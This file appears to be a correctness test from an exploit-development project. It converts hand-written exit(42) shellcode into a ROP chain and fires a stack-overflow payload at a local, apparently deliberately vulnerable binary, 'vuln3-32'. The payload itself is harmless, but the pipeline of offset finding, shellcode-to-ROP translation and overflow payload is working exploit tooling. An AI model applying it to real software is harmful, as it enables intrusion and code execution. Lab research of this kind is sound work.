"""
M4 second correctness check: exit(42) shellcode.

Different syscall (exit, not execve), no memory writes at all, and a
single inc-eax rather than eleven -- exercises mov-imm, xor-zeroing and
inc through shellcode_to_rop on a shellcode shape unlike the execve one,
strengthening the "works for more than just execve" claim.

Note on the exit code: 0x0000002a (42) as a literal 32-bit immediate has
three null bytes, which the no-null-byte guard correctly rejects -- the
mov-immediate path in shellcode_to_rop pushes immediates as literal pop
values with no xor+inc fallback for small numbers (unlike M2, which
special-cased the syscall number specifically). Rather than widen the
general translator for this one case, we pick 0x2a2a2a2a instead: every
byte is 0x2a (no nulls anywhere), and since the Unix exit status is only
the low 8 bits of the value passed to exit(), the process still reports
exit code 42.
"""
import os
import shutil
import tempfile

from pwn import asm, context, process

from offset_finder import find_offset
from shellcode_to_rop import shellcode_to_rop

BINARY = os.path.abspath('../targets/vuln3-32')
EXIT_CODE_WORD = 0x2a2a2a2a  # low byte 0x2a == 42, no null bytes in any byte


def build_exit_shellcode(code_word):
    context.arch = 'i386'
    return asm(f"""
    mov ebx, {code_word}
    xor eax, eax
    inc eax
    int 0x80
    """)


def main():
    original_cwd = os.getcwd()
    scratch_dir = tempfile.mkdtemp(dir=os.path.expanduser('~'))
    try:
        local_binary = os.path.join(scratch_dir, os.path.basename(BINARY))
        shutil.copy(BINARY, local_binary)
        os.chmod(local_binary, 0o755)
        os.chdir(scratch_dir)

        offset = find_offset(local_binary)
        shellcode = build_exit_shellcode(EXIT_CODE_WORD)
        print(f"hand-written shellcode: {len(shellcode)} bytes")

        chain = shellcode_to_rop(local_binary, shellcode)
        print(f"translated chain: {len(chain)} bytes, "
              f"{len(chain) // 4} gadget addresses")

        payload = b'A' * offset + chain
        with open('exploit_payload', 'wb') as f:
            f.write(payload)

        p = process([local_binary, 'exploit_payload'])
        p.recvall(timeout=2)
        code = p.poll()
        print(f"process exit code: {code} (expected 42)")
    finally:
        os.chdir(original_cwd)
        shutil.rmtree(scratch_dir, ignore_errors=True)


if __name__ == '__main__':
    main()
